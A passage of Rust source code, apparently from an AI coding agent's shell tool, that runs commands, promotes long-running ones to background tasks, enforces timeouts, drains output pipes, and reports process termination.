            };
            let port_info = if !detected_ports.is_empty() {
                let mut parts = Vec::with_capacity(detected_ports.len());
                for port in &detected_ports {
                    parts.push(if port_accepts_loopback(*port).await {
                        format!("{port} (accepting on 127.0.0.1)")
                    } else {
                        format!("{port} (not reachable on 127.0.0.1 yet)")
                    });
                }
                format!("\nPort: {}", parts.join(", "))
            } else {
                String::new()
            };

            spawn_background_monitor(BackgroundMonitorArgs {
                live: Arc::clone(&live),
                runtime: Arc::clone(&runtime),
                child,
                #[cfg(windows)]
                job_guard,
                temp_script_guard,
                child_pid,
                stdout,
                stderr,
                stdout_done,
                stderr_done,
                stdout_decode,
                stderr_decode,
                bg_writer,
                hard_deadline: None,
            });

            let unverified_note = if initial_output.trim().is_empty() && detected_ports.is_empty() {
                "\n[Note: no output and no listening port detected yet — the process is alive \
                 but its readiness is UNVERIFIED; if you rely on this service, you may read the \
                 log path once to confirm readiness, but do not repeatedly poll the log.]"
            } else {
                ""
            };
            let norm_log = bg_log_path_display.replace('\\', "/");
            let cancelled_note = if startup_observation_cancelled {
                "\n\n[Note: the turn was cancelled while observing startup. The process was already \
                 spawned and remains detached; use the PID or task_id above to stop it.]"
            } else {
                ""
            };
            let elapsed = now_unix_ms().saturating_sub(started_at_ms) / 1000;
            let elapsed_display =
                jeikcode_kernel::task_coordinator::format_duration_compact(elapsed);
            let scheduling = jeikcode_kernel::task_coordinator::BACKGROUND_SCHEDULING_GUIDANCE;
            let template = if spawn_kind == TaskKind::UserHandoff {
                format!(
                    "\n--------------------------------------------------------------------------------\n\
                     [Running in background (user-owned)]\n\
                     Task ID: {task_id}\n\
                     {pid_info}{port_info}{unverified_note}\n\
                     Elapsed: {elapsed_display}\n\
                     Log Path: {norm_log}\n\n\
                     {scheduling}\n\n\
                     Actions:\n\
                     - If this task appears to be running much longer than expected or has become abnormal, stop it with:\n\
                       `task_ctl(action=\"kill\", task_id=\"{task_id}\", reason=\"...\")`.\n\
                     --------------------------------------------------------------------------------"
                )
            } else {
                format!(
                    "\n--------------------------------------------------------------------------------\n\
                     [Service running in background]\n\
                     Task ID: {task_id}\n\
                     {pid_info}{port_info}{unverified_note}\n\
                     Elapsed: {elapsed_display}\n\
                     Log Path: {norm_log}\n\n\
                     Actions:\n\
                     - If this service appears to be running much longer than expected or has become abnormal, stop it with:\n\
                       `task_ctl(action=\"kill\", task_id=\"{task_id}\", reason=\"...\")`.\n\
                     --------------------------------------------------------------------------------"
                )
            };
            let mut result = ok(format!("{initial_output}{template}{cancelled_note}"));
            result.background_meta = Some(ToolBackgroundMeta {
                kind: spawn_kind,
                task_id,
                pid: Some(pid_num),
                log_path: Some(bg_log_path_display.clone()),
                command: Some(effective_command.clone()),
            });
            return annotate(result);
        }

        let redirect_target = output_redirect_target(&effective_command);
        if let Some(target) = redirect_target.as_ref() {
            progress.emit(format!(
                "[note: stdout is redirected to `{target}`; live output stays empty until the command exits. \
                 Inspect the file with read(path=\"{target}\", offset=-50).]\n"
            ));
        }
        let heartbeat_interval = silent_run_heartbeat();
        let mut heartbeat_due = Instant::now() + heartbeat_interval;

        enum Drive {
            Result(ToolResult),
            PromoteToBackground,
        }

        let promote_secs = effective_promote_secs();
        let promote_deadline = started + Duration::from_secs(promote_secs);
        let early_promote_allowed = !runtime.is_child_isolated();
        let promote_enabled = early_promote_allowed && max_timeout > promote_secs;
        let mut coord_promote_rx = early_promote_allowed
            .then(|| runtime.coordinator())
            .flatten()
            .map(|c| c.subscribe_early_promote());

        let hard_sleep = tokio::time::sleep_until(tokio::time::Instant::from_std(hard_deadline));
        tokio::pin!(hard_sleep);
        let promote_sleep =
            tokio::time::sleep_until(tokio::time::Instant::from_std(promote_deadline));
        tokio::pin!(promote_sleep);

        let driven: Drive = loop {
            let until_heartbeat = heartbeat_due.saturating_duration_since(Instant::now());
            let elapsed_since_last_byte = last_byte
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .elapsed();
            let fast_interactive_sleep = if elapsed_since_last_byte < Duration::from_secs(2) {
                Duration::from_secs(2).saturating_sub(elapsed_since_last_byte)
            } else {
                Duration::from_secs(1)
            };

            tokio::select! {
                biased;
                _ = ctx.cancel.cancelled() => {
                    live.claim_stop_origin(StopOrigin::User);
                    live.mark_draining_exit();
                    #[cfg(windows)]
                    crate::process_utils::kill_windows_tree_ref(job_guard.as_deref(), child_pid);
                    #[cfg(not(target_os = "windows"))]
                    if let Some(pgid) = child_pid {
                        unsafe { killpg(pgid as i32, SIGKILL) };
                    }
                    let mut pipe_ctx = PipeDrainCtx {
                        stdout: &mut stdout,
                        stderr: &mut stderr,
                        stdout_done: &mut stdout_done,
                        stderr_done: &mut stderr_done,
                        stdout_decode: &mut stdout_decode,
                        stderr_decode: &mut stderr_decode,
                        stdout_cap: Some(&stdout_cap),
                        stderr_cap: Some(&stderr_cap),
                        live: &live,
                        bg_writer: None,
                        progress: Some(&progress),
                        live_sent: Some(&live_sent),
                    };
                    drain_pipes(&mut pipe_ctx).await;
                    runtime.unregister_live_bash(child_pid_val);
                    let (out, errb) = snapshot();
                    break Drive::Result(with_exit_status(
                        err(with_note(&out, &errb, "bash: cancelled before completion.")),
                        killed_exit_status(),
                    ));
                }
                _ = live.kill.cancelled() => {
                    live.claim_stop_origin(StopOrigin::User);
                    live.mark_draining_exit();
                    #[cfg(windows)]
                    crate::process_utils::kill_windows_tree_ref(job_guard.as_deref(), child_pid);
                    #[cfg(not(target_os = "windows"))]
                    if let Some(pgid) = child_pid {
                        unsafe { killpg(pgid as i32, SIGKILL) };
                    }
                    let mut pipe_ctx = PipeDrainCtx {
                        stdout: &mut stdout,
                        stderr: &mut stderr,
                        stdout_done: &mut stdout_done,
                        stderr_done: &mut stderr_done,
                        stdout_decode: &mut stdout_decode,
                        stderr_decode: &mut stderr_decode,
                        stdout_cap: Some(&stdout_cap),
                        stderr_cap: Some(&stderr_cap),
                        live: &live,
                        bg_writer: None,
                        progress: Some(&progress),
                        live_sent: Some(&live_sent),
                    };
                    drain_pipes(&mut pipe_ctx).await;
                    runtime.unregister_live_bash(child_pid_val);
                    progress.emit("[task was terminated]\n".to_string());
                    let (out, errb) = snapshot();
                    break Drive::Result(with_exit_status(
                        err(with_note(&out, &errb, "bash: task was terminated.")),
                        killed_exit_status(),
                    ));
                }
                // 控制面优先于数据面：硬超时必须排在 stdout/stderr 读取之前
                _ = &mut hard_sleep => {
                    live.timed_out.store(true, Ordering::SeqCst);
                    live.mark_draining_exit();
                    #[cfg(windows)]
                    crate::process_utils::kill_windows_tree_ref(job_guard.as_deref(), child_pid);
                    #[cfg(not(target_os = "windows"))]
                    if let Some(pgid) = child_pid {
                        unsafe { killpg(pgid as i32, SIGKILL) };
                    }
                    let mut pipe_ctx = PipeDrainCtx {
                        stdout: &mut stdout,
                        stderr: &mut stderr,
                        stdout_done: &mut stdout_done,
                        stderr_done: &mut stderr_done,
                        stdout_decode: &mut stdout_decode,
                        stderr_decode: &mut stderr_decode,
                        stdout_cap: Some(&stdout_cap),
                        stderr_cap: Some(&stderr_cap),
                        live: &live,
                        bg_writer: None,
                        progress: Some(&progress),
                        live_sent: Some(&live_sent),
                    };
                    drain_pipes(&mut pipe_ctx).await;
                    runtime.unregister_live_bash(child_pid_val);
                    let (out, errb) = snapshot();
                    break Drive::Result(with_exit_status(
                        err(with_note(
                            &out,
                            &errb,
                            &format!(
                                "bash: reached configured max_timeout_secs ({max_timeout}s); the process was stopped."
                            ),
                        )),
                        killed_exit_status(),
                    ));
                }
                status = child.wait() => {
                    #[cfg(not(target_os = "windows"))]
                    {
                        child.terminated = true;
                    }
                    #[cfg(target_os = "windows")]
                    if let Some(job) = job_guard.as_ref() {
                        job.terminate_background_helpers();
                        job.disarm_kill_on_close();
                    }
                    live.mark_draining_exit();
                    let mut pipe_ctx = PipeDrainCtx {
                        stdout: &mut stdout,
                        stderr: &mut stderr,
                        stdout_done: &mut stdout_done,
                        stderr_done: &mut stderr_done,
                        stdout_decode: &mut stdout_decode,
                        stderr_decode: &mut stderr_decode,
                        stdout_cap: Some(&stdout_cap),
                        stderr_cap: Some(&stderr_cap),
                        live: &live,
                        bg_writer: None,
                        progress: Some(&progress),
                        live_sent: Some(&live_sent),
                    };
                    drain_pipes(&mut pipe_ctx).await;
                    runtime.unregister_live_bash(child_pid_val);
                    break Drive::Result(match status {
                        Ok(st) => {
                            let (out, errb) = snapshot();
                            with_exit_status(
                                ok(format_streams(&out, &errb, Some((st.success(), st.code())), false)),
                                tool_exit_status(&st),
                            )
                        }
                        Err(e) => err(format!("bash: error running command: {e}")),
                    });
                }
                _ = &mut promote_sleep, if promote_enabled => {
                    break Drive::PromoteToBackground;
                }
                _ = live.early_promote.cancelled(), if early_promote_allowed => {
                    break Drive::PromoteToBackground;
                }
                _ = async {
                    match coord_promote_rx.as_mut() {
                        Some(rx) => {
                            let _ = rx.changed().await;
                        }
                        None => std::future::pending::<()>().await,
                    }
                }, if early_promote_allowed => {
                    break Drive::PromoteToBackground;
                }
                n = stdout.read(&mut out_buf), if !stdout_done => {
                    match n {
                        Ok(0) => stdout_done = true,
                        Ok(n) => {
                            *last_byte.lock().unwrap_or_else(|e| e.into_inner()) = Instant::now();
                            heartbeat_due = Instant::now() + heartbeat_interval;
                            extend_capped(
                                &mut *stdout_cap.lock().unwrap_or_else(|e| e.into_inner()),
                                &out_buf[..n],
                                MAX_STREAM_CAPTURE_BYTES,
                            );
                            if let Some(chunk) = decode_stream_chunk(&mut stdout_decode, &out_buf[..n], false) {
                                emit_live_chunk(&progress, live_sent.as_ref(), &chunk);
                                live.push_log_chunk(LogStream::Stdout, &chunk);
                            }
                            tokio::task::yield_now().await;
                        }
                        Err(_) => stdout_done = true,
                    }
                }
                n = stderr.read(&mut err_buf), if !stderr_done => {
                    match n {
                        Ok(0) => stderr_done = true,
                        Ok(n) => {
                            *last_byte.lock().unwrap_or_else(|e| e.into_inner()) = Instant::now();
                            heartbeat_due = Instant::now() + heartbeat_interval;
                            extend_capped(
                                &mut *stderr_cap.lock().unwrap_or_else(|e| e.into_inner()),
                                &err_buf[..n],
                                MAX_STREAM_CAPTURE_BYTES,
                            );
                            if let Some(chunk) = decode_stream_chunk(&mut stderr_decode, &err_buf[..n], false) {
                                emit_live_chunk(&progress, live_sent.as_ref(), &chunk);
                                live.push_log_chunk(LogStream::Stderr, &chunk);
                            }
                            tokio::task::yield_now().await;
                        }
                        Err(_) => stderr_done = true,
                    }
                }
                _ = tokio::time::sleep(fast_interactive_sleep), if has_output() => {
                    let (out, errb) = snapshot();
                    if let Some(fp) = detect_interactive_prompt_or_tui(&out, &errb) {
                        let should_terminate = match fp {
                            InteractiveFingerprint::FullScreenTui => true,
                            InteractiveFingerprint::TrailingPrompt(_) => {
                                #[cfg(windows)]
                                let vitals = sample_process_vitals_ref(child_pid, job_guard.as_deref()).await;
                                #[cfg(not(windows))]
                                let vitals = sample_process_vitals_ref(child_pid).await;
                                vitals.is_some_and(|v| v.cpu_busy == Some(false))
                            }
                        };
                        if should_terminate {
                            live.mark_draining_exit();
                            let kind_str = match fp {
                                InteractiveFingerprint::FullScreenTui => "interactive full-screen TUI (alternate screen buffer)",
                                InteractiveFingerprint::TrailingPrompt(desc) => desc,
                            };
                            #[cfg(windows)]
                            crate::process_utils::kill_windows_tree_ref(job_guard.as_deref(), child_pid);
                            #[cfg(not(target_os = "windows"))]
                            if let Some(pgid) = child_pid {
                                unsafe { killpg(pgid as i32, SIGKILL) };
                            }
                            runtime.unregister_live_bash(child_pid_val);
                            let (out, errb) = snapshot();
                            break Drive::Result(with_exit_status(
                                err(with_note(
                                    &out,
                                    &errb,
                                    &format!(
                                        "bash: process stalled waiting for interactive input ({kind_str}). \
                                         In non-interactive agent execution, please pass non-interactive flags (e.g. -y/--yes) or use dedicated tools."
                                    ),
                                )),
                                killed_exit_status(),
                            ));
                        }
                    }
                }
                _ = tokio::time::sleep(until_heartbeat) => {
                    let secs = started.elapsed().as_secs();
                    let silent_for = last_byte
                        .lock()
                        .unwrap_or_else(|e| e.into_inner())
                        .elapsed()
                        .as_secs();
                    let redirected = if redirect_target.is_some() {
                        "; stdout is redirected to a file"
                    } else {
                        ""
                    };
                    progress.emit(format!(
                        "[still running: {secs}s total, {silent_for}s without output (pid {child_pid_val}){redirected}]\n"
                    ));
                    heartbeat_due = Instant::now() + heartbeat_interval;
                }
            }
        };

        match driven {
            Drive::Result(r) => annotate(r),
            Drive::PromoteToBackground => {
                let (init_out, init_err) = snapshot();
                let captured = format_streams(&init_out, &init_err, None, false);
                let pid_num = child_pid.unwrap_or(0);
                let bg_writer = tokio::time::timeout(
                    Duration::from_secs(1),
                    BackgroundLogWriter::create(&session_id, pid_num, &captured),
                )
                .await
                .ok()
                .and_then(|r| r.ok());
                let bg_log_path_display = bg_writer
                    .as_ref()
                    .map(|w| w.path_display())
                    .unwrap_or_else(|| format!("jeikcode-back-{session_id}-{pid_num}.log"));
                let coord_opt = runtime.coordinator();
                let _gate = coord_opt.as_ref().map(|c| c.enter_promotion_gate());
                live.promote_to_background(TaskKind::PromotedForeground, &bg_log_path_display);
                if let Some(ref coord) = coord_opt {
                    coord.register_task(jeikcode_kernel::task_coordinator::TrackedTaskEntry {
                        task_id: task_id.clone(),
                        kind: TaskKind::PromotedForeground,
                        pty: false,
                        state: jeikcode_kernel::task_coordinator::LiveState::Running,
                        command: effective_command.clone(),
                        pid: pid_num,
                        log_path: Some(bg_log_path_display.clone()),
                        hard_limit_secs: max_timeout,
                        started_at_ms,
                        started_at: started,
                        warning_sent: false,
                        kill: live.kill.clone(),
                    });
                }
                drop(_gate);
                runtime.seed_pulse_vitals_baseline(&task_id);
                #[cfg(feature = "session")]
                if let Some((ledger_path, boot_id)) = runtime.task_ledger_binding() {
                    let _ = crate::session::upsert_running_task_at(
                        &ledger_path,
                        crate::session::PersistedRunningTask {
                            daemon_boot_id: boot_id,
                            task_id: task_id.clone(),
                            kind: TaskKind::PromotedForeground,
                            command: effective_command.clone(),
                            pid: pid_num,
                            log_path: bg_log_path_display.clone(),
                            started_at_ms,
                            hard_limit_secs: max_timeout,
                        },
                    );
                }

                let workloads = collect_workloads(child_pid, false).await;
                let pid_info = match child_pid {
                    Some(pid) => render_background_pid_block(pid, &workloads),
                    None => "PID: unknown".to_string(),
                };
                let ctx_window = self.current_context_window();
                let body = build_promoted_tool_output(
                    &effective_command,
                    &task_id,
                    &pid_info,
                    &bg_log_path_display,
                    max_timeout,
                    &captured,
                    ctx_window,
                );
                // The 20s promotion snapshot is the first report to the model:
                // advance the cursor so the first ProgressPulse only includes
                // lines emitted after the foreground gate.
                live.seed_reported_cursor();

                spawn_background_monitor(BackgroundMonitorArgs {
                    live: Arc::clone(&live),
                    runtime: Arc::clone(&runtime),
                    child,
                    #[cfg(windows)]
                    job_guard,
                    temp_script_guard,
                    child_pid,
                    stdout,
                    stderr,
                    stdout_done,
                    stderr_done,
                    stdout_decode,
                    stderr_decode,
                    bg_writer,
                    hard_deadline: Some(hard_deadline),
                });

                let mut result = ok(body);
                result.background_meta = Some(ToolBackgroundMeta {
                    kind: TaskKind::PromotedForeground,
                    task_id,
                    pid: child_pid,
                    log_path: Some(bg_log_path_display.clone()),
                    command: Some(effective_command.clone()),
                });
                annotate(result)
            }
        }
    }
}

/// 共享管道排空上下文（2 秒硬超时防止孙子进程继承 fd 导致挂死），统一服务于前台退、常驻后台与 20s 升后台。
struct PipeDrainCtx<'a> {
    stdout: &'a mut tokio::process::ChildStdout,
    stderr: &'a mut tokio::process::ChildStderr,
    stdout_done: &'a mut bool,
    stderr_done: &'a mut bool,
    stdout_decode: &'a mut Vec<u8>,
    stderr_decode: &'a mut Vec<u8>,
    stdout_cap: Option<&'a Mutex<Vec<u8>>>,
    stderr_cap: Option<&'a Mutex<Vec<u8>>>,
    live: &'a LiveBash,
    bg_writer: Option<&'a mut BackgroundLogWriter>,
    progress: Option<&'a ProgressSink>,
    live_sent: Option<&'a AtomicUsize>,
}

async fn drain_pipes(ctx: &mut PipeDrainCtx<'_>) {
    let mut out_buf = vec![0u8; 16384];
    let mut err_buf = vec![0u8; 16384];
    let mut bg_writer = ctx.bg_writer.take();

    let drain_fut = async {
        while !*ctx.stdout_done {
            match ctx.stdout.read(&mut out_buf).await {
                Ok(0) | Err(_) => *ctx.stdout_done = true,
                Ok(n) => {
                    if let Some(cap) = ctx.stdout_cap {
                        extend_capped(
                            &mut *cap.lock().unwrap_or_else(|e| e.into_inner()),
                            &out_buf[..n],
                            MAX_STREAM_CAPTURE_BYTES,
                        );
                    }
                    if let Some(chunk) =
                        decode_stream_chunk(ctx.stdout_decode, &out_buf[..n], false)
                    {
                        if let Some(ref mut writer) = bg_writer {
                            let _ = writer.append(&chunk).await;
                        }
                        ctx.live.push_log_chunk(LogStream::Stdout, &chunk);
                        if let (Some(p), Some(sent)) = (ctx.progress, ctx.live_sent) {
                            emit_live_chunk(p, sent, &chunk);
                        }
                    }
                }
            }
        }
        if let Some(chunk) = decode_stream_chunk(ctx.stdout_decode, &[], true) {
            if let Some(ref mut writer) = bg_writer {
                let _ = writer.append(&chunk).await;
            }
            ctx.live.push_log_chunk(LogStream::Stdout, &chunk);
            if let (Some(p), Some(sent)) = (ctx.progress, ctx.live_sent) {
                emit_live_chunk(p, sent, &chunk);
            }
        }

        while !*ctx.stderr_done {
            match ctx.stderr.read(&mut err_buf).await {
                Ok(0) | Err(_) => *ctx.stderr_done = true,
                Ok(n) => {
                    if let Some(cap) = ctx.stderr_cap {
                        extend_capped(
                            &mut *cap.lock().unwrap_or_else(|e| e.into_inner()),
                            &err_buf[..n],
                            MAX_STREAM_CAPTURE_BYTES,
                        );
                    }
                    if let Some(chunk) =
                        decode_stream_chunk(ctx.stderr_decode, &err_buf[..n], false)
                    {
                        if let Some(ref mut writer) = bg_writer {
                            let _ = writer.append(&chunk).await;
                        }
                        ctx.live.push_log_chunk(LogStream::Stderr, &chunk);
                        if let (Some(p), Some(sent)) = (ctx.progress, ctx.live_sent) {
                            emit_live_chunk(p, sent, &chunk);
                        }
                    }
                }
            }
        }
        if let Some(chunk) = decode_stream_chunk(ctx.stderr_decode, &[], true) {
            if let Some(ref mut writer) = bg_writer {
                let _ = writer.append(&chunk).await;
            }
            ctx.live.push_log_chunk(LogStream::Stderr, &chunk);
            if let (Some(p), Some(sent)) = (ctx.progress, ctx.live_sent) {
                emit_live_chunk(p, sent, &chunk);
            }
        }
        ctx.live.flush_log_chunks();
    };

    let _ = tokio::time::timeout(Duration::from_secs(2), drain_fut).await;
    ctx.live.flush_log_chunks();
    if let Some(writer) = bg_writer {
        let _ = writer.flush().await;
    }
}

async fn collect_workloads(
    #[allow(unused_variables)] child_pid: Option<u32>,
    #[allow(unused_variables)] skip: bool,
) -> Vec<(u32, Option<u32>, String)> {
    #[cfg(target_os = "windows")]
    if skip {
        Vec::new()
    } else {
        let rows = match child_pid {
            Some(pid) => windows_descendant_rows(pid),
            None => Vec::new(),
        };
        let leaves = workload_leaves(&rows);
        let winpids: Vec<u32> = leaves.iter().map(|(pid, _)| *pid).collect();
        let mut msys = tokio::time::timeout(Duration::from_secs(1), msys_pids_for(&winpids))
            .await
            .ok()
            .unwrap_or_default();
        leaves
            .into_iter()
            .map(|(pid, name)| (pid, msys.remove(&pid), name))
            .collect()
    }
    #[cfg(not(target_os = "windows"))]
    {
        Vec::new()
    }
}

fn format_termination_stamp(
    reason: &TaskExitReason,
    elapsed_secs: u64,
    total_lines: u64,
) -> String {
    match reason {
        TaskExitReason::InternalUserStop => format!(
            "[jeikcode] 🛑 Process terminated by user (Terminated by User)\n\
             [jeikcode] Preserved {total_lines} lines | elapsed={elapsed_secs}s | process tree reclaimed."
        ),
        TaskExitReason::AgentStop => format!(
            "[jeikcode] 🛑 Process stopped by agent (task_ctl)\n\
             [jeikcode] Preserved {total_lines} lines | elapsed={elapsed_secs}s | process tree reclaimed."
        ),
        TaskExitReason::HardTimeout => format!(
            "[jeikcode] ⏰ Process stopped at configured max_timeout_secs hard limit\n\
             [jeikcode] Preserved {total_lines} lines | elapsed={elapsed_secs}s | process tree reclaimed."
        ),
        TaskExitReason::ExternalKillOrSignal { signal, code } => format!(
            "[jeikcode] ⚡ Process terminated externally (signal={signal:?}, code={code:?})\n\
             [jeikcode] Preserved {total_lines} lines | elapsed={elapsed_secs}s."
        ),
        TaskExitReason::NormalExit { code } => format!(
            "[jeikcode] ✓ Process exited cleanly (exit code {code})\n\
             [jeikcode] Preserved {total_lines} lines | elapsed={elapsed_secs}s."
        ),
        TaskExitReason::CommandErrorExit { code } => format!(
            "[jeikcode] ✗ Process exited with error (exit code {code})\n\
             [jeikcode] Preserved {total_lines} lines | elapsed={elapsed_secs}s."
        ),
    }
}

struct BackgroundMonitorArgs {
    live: Arc<LiveBash>,
    runtime: Arc<BashRuntimeState>,
    #[cfg(windows)]
    child: tokio::process::Child,
    #[cfg(not(target_os = "windows"))]
    child: PgroupChild,
    #[cfg(windows)]
    job_guard: Option<Arc<crate::process_utils::JobHandle>>,
    temp_script_guard: Option<TempScriptGuard>,
    child_pid: Option<u32>,
    stdout: tokio::process::ChildStdout,
    stderr: tokio::process::ChildStderr,
    stdout_done: bool,
    stderr_done: bool,
    stdout_decode: Vec<u8>,
    stderr_decode: Vec<u8>,
    bg_writer: Option<BackgroundLogWriter>,
    hard_deadline: Option<Instant>,
}

fn spawn_background_monitor(args: BackgroundMonitorArgs) {
    tokio::spawn(async move {
        #[cfg(windows)]
        let _keep_job = args.job_guard;
        let _keep_temp_script = args.temp_script_guard;
        let mut bg_child = args.child;
        let mut bg_stdout = args.stdout;
        let mut bg_stderr = args.stderr;
        let mut out_buf = vec![0u8; 16384];
        let mut err_buf = vec![0u8; 16384];
        let mut out_done = args.stdout_done;
        let mut err_done = args.stderr_done;
        let mut out_dec = args.stdout_decode;
        let mut err_dec = args.stderr_decode;
        let mut bg_writer = args.bg_writer;
        let bg_live = args.live;
        let bg_runtime = args.runtime;
        let bg_pid = bg_live.pid;
        let hard_deadline = args.hard_deadline;

        let exit_status = loop {
            let until_hard = hard_deadline
                .map(|d| d.saturating_duration_since(Instant::now()))
                .unwrap_or(Duration::from_secs(86_400 * 365));
            tokio::select! {
                biased;
                _ = bg_live.kill.cancelled() => {
                    #[cfg(windows)]
                    crate::process_utils::kill_windows_tree_ref(
                        _keep_job.as_deref(),
                        args.child_pid,
                    );
                    #[cfg(not(target_os = "windows"))]
                    if let Some(pgid) = args.child_pid {
                        unsafe { killpg(pgid as i32, SIGKILL) };
                    }
                    let _ = tokio::time::timeout(Duration::from_millis(500), bg_child.wait()).await;
                    #[cfg(not(target_os = "windows"))]
                    bg_child.mark_terminated();
                    break None;
                }
                _ = tokio::time::sleep(until_hard), if hard_deadline.is_some() => {
                    bg_live.timed_out.store(true, Ordering::SeqCst);
                    #[cfg(windows)]
                    crate::process_utils::kill_windows_tree_ref(
                        _keep_job.as_deref(),
                        args.child_pid,
                    );
                    #[cfg(not(target_os = "windows"))]
                    if let Some(pgid) = args.child_pid {
                        unsafe { killpg(pgid as i32, SIGKILL) };
                    }
                    let _ = tokio::time::timeout(Duration::from_millis(500), bg_child.wait()).await;
                    #[cfg(not(target_os = "windows"))]
                    bg_child.mark_terminated();
                    break None;
                }
                status = bg_child.wait() => {
                    #[cfg(not(target_os = "windows"))]
                    bg_child.mark_terminated();
                    let task_kind = bg_live
                        .background_kind()
                        .unwrap_or(TaskKind::PromotedForeground);
                    #[cfg(windows)]
                    if let Some(job) = _keep_job.as_ref() {
                        if matches!(task_kind, TaskKind::PromotedForeground) {
                            // one_shot shell finished: remaining job members are orphan
                            // helpers (e.g. MSVC vctip.exe) or abandoned descendants.
                            // Do not let them keep the task falsely running; reclaim them
                            // before the job guard drops so no orphan survives.
                            if job.active_processes().unwrap_or(0) > 0 {
                                job.terminate();
                            }
                        } else {
                            // service/handoff: keep tracking real workload descendants,
                            // but ignore/reclaim non-workload build/console helpers.
                            loop {
                                if job.only_background_helpers_remain() {
                                    job.terminate();
                                    break;
                                }
                                if job.active_processes().unwrap_or(0) == 0 {
                                    break;
                                }
                                if bg_live.kill.is_cancelled() {
                                    job.terminate();
                                    break;
                                }
                                tokio::time::sleep(Duration::from_millis(150)).await;
                            }
                        }
                    }
                    #[cfg(not(target_os = "windows"))]
                    if let Some(pgid) = args.child_pid {
                        if matches!(task_kind, TaskKind::PromotedForeground) {
                            // one_shot shell finished: reap any remaining process-group
                            // descendants instead of leaving an orphaned tree behind.
                            if crate::process_utils::pgroup_is_alive(pgid) {
                                unsafe { killpg(pgid as i32, SIGKILL) };
                            }
                        } else {
                            loop {
                                let alive = unsafe { killpg(pgid as i32, 0) } == 0;
                                if !alive {
                                    break;
                                }
                                if bg_live.kill.is_cancelled() {
                                    unsafe { killpg(pgid as i32, SIGKILL) };
                                    break;
                                }
                                tokio::time::sleep(Duration::from_millis(150)).await;
                            }
                        }
                    }
                    break status.ok();
                }
                n = bg_stdout.read(&mut out_buf), if !out_done => {
                    match n {
                        Ok(0) => out_done = true,
                        Ok(n) => {
                            if let Some(chunk) = decode_stream_chunk(&mut out_dec, &out_buf[..n], false) {
                                if let Some(ref mut writer) = bg_writer {
                                    let _ = writer.append(&chunk).await;
                                }
                                bg_live.push_log_chunk(LogStream::Stdout, &chunk);
                            }
                        }
                        Err(_) => out_done = true,
                    }
                }
                n = bg_stderr.read(&mut err_buf), if !err_done => {
                    match n {
                        Ok(0) => err_done = true,
                        Ok(n) => {
                            if let Some(chunk) = decode_stream_chunk(&mut err_dec, &err_buf[..n], false) {
                                if let Some(ref mut writer) = bg_writer {
                                    let _ = writer.append(&chunk).await;
                                }
                                bg_live.push_log_chunk(LogStream::Stderr, &chunk);
                            }
                        }
                        Err(_) => err_done = true,
                    }
                }
            }
        };

        let task_kind = bg_live
            .background_kind()
            .unwrap_or(TaskKind::PromotedForeground);
        let coord_opt = bg_runtime.coordinator();
        let claimed_coord = coord_opt
            .as_ref()
            .is_some_and(|c| c.claim_task_exit(&bg_live.task_id));
        bg_live.mark_draining_exit();
        let mut pipe_ctx = PipeDrainCtx {
            stdout: &mut bg_stdout,
            stderr: &mut bg_stderr,
            stdout_done: &mut out_done,
            stderr_done: &mut err_done,
            stdout_decode: &mut out_dec,
            stderr_decode: &mut err_dec,
            stdout_cap: None,
            stderr_cap: None,
            live: &bg_live,
            bg_writer: bg_writer.as_mut(),
            progress: None,
            live_sent: None,
        };
        drain_pipes(&mut pipe_ctx).await;

        let reason = classify_task_exit(
            exit_status.as_ref(),
            bg_live.stop_origin(),
            bg_live.timed_out.load(Ordering::SeqCst),
        );
        let duration_secs = bg_live.started_at.elapsed().as_secs();
        if let Some(ref mut writer) = bg_writer {
            let stamp =
                format_termination_stamp(&reason, duration_secs, writer.total_lines_emitted());
            let _ = writer.stamp_termination(&stamp).await;
        }
        let log_path = bg_live.log_path();
        let (_, _, tail_lines) = bg_live.delta_tail_since_last_report(5);
        bg_runtime.unregister_live_bash(bg_pid);

        #[cfg(feature = "session")]
        let ledger_binding = bg_runtime.task_ledger_binding();
        #[cfg(feature = "session")]
        if let Some((ref ledger_path, _)) = ledger_binding {
            let _ = crate::session::remove_running_task_at(ledger_path, &bg_live.task_id);
        }

        let live_wakeup = coord_opt
            .as_ref()
            .is_some_and(|c| c.can_deliver_live_interrupt());
        let agent_stop = matches!(&reason, TaskExitReason::AgentStop);

        if agent_stop {
            // Agent 主动停止：`task_ctl` 已同步拿到终态，静默收口协调器，不投递中断、不弹卡。
            #[cfg(feature = "session")]
            if let Some((ref ledger_path, _)) = ledger_binding {
                record_closed_task_for_exit(
                    ledger_path,
                    &bg_live,
                    task_kind,
                    &reason,
                    duration_secs,
                    log_path.as_deref(),
                    &tail_lines,
                    false,
                    None,
                    0,
                );
            }
            if claimed_coord {
                if let Some(ref coord) = coord_opt {
                    coord.finish_task_without_interrupt(&bg_live.task_id);
                }
            }
            bg_live.publish_terminal(reason, duration_secs);
        } else {
            #[cfg(feature = "session")]
            if let Some((ref ledger_path, _)) = ledger_binding {
                record_closed_task_for_exit(
                    ledger_path,
                    &bg_live,
                    task_kind,
                    &reason,
                    duration_secs,
                    log_path.as_deref(),
                    &tail_lines,
                    false,
                    None,
                    0,
                );
            }
            if !live_wakeup && claimed_coord {
                if let Some(ref coord) = coord_opt {
                    coord.finish_task_without_interrupt(&bg_live.task_id);
                }
            }
            bg_live.publish_terminal(reason.clone(), duration_secs);
            if claimed_coord && live_wakeup {
                if let Some(ref coord) = coord_opt {
                    if let Some(event) = build_terminal_interrupt_event(
                        &bg_live.task_id,
                        task_kind,
                        false,
                        None,
                        &bg_live.command,
                        &reason,
                        duration_secs,
                        log_path,
                        &tail_lines,
                        None,
                    ) {
                        coord.push_interrupt_blocking_gate(event).await;
                        #[cfg(feature = "session")]
                        if let Some((ref ledger_path, _)) = ledger_binding {
                            let _ = crate::session::remove_pending_closure_at(
                                ledger_path,
                                &bg_live.task_id,
                            );
                        }
                    }
                }
            }
        }
    });
}

fn build_pty_command_builder(
    effective_command: &str,
    shell_mode: ShellMode,
    cwd: &std::path::Path,
    prepared: &tokio::process::Command,
) -> portable_pty::CommandBuilder {
    #[cfg(windows)]
    {
        if shell_mode == ShellMode::Powershell {
            let mut b = portable_pty::CommandBuilder::new("powershell.exe");
            b.args(["-NoLogo", "-NoProfile", "-Command", effective_command]);
            b.cwd(cwd);
            b.env("TERM", "xterm-256color");
            b.env("COLORTERM", "truecolor");
            return b;
        }
        if shell_mode == ShellMode::Cmd || detect_windows_bash().is_none() {
            let mut b = portable_pty::CommandBuilder::new("cmd.exe");
            b.args(["/D", "/C", effective_command]);
            b.cwd(cwd);
            b.env("TERM", "xterm-256color");
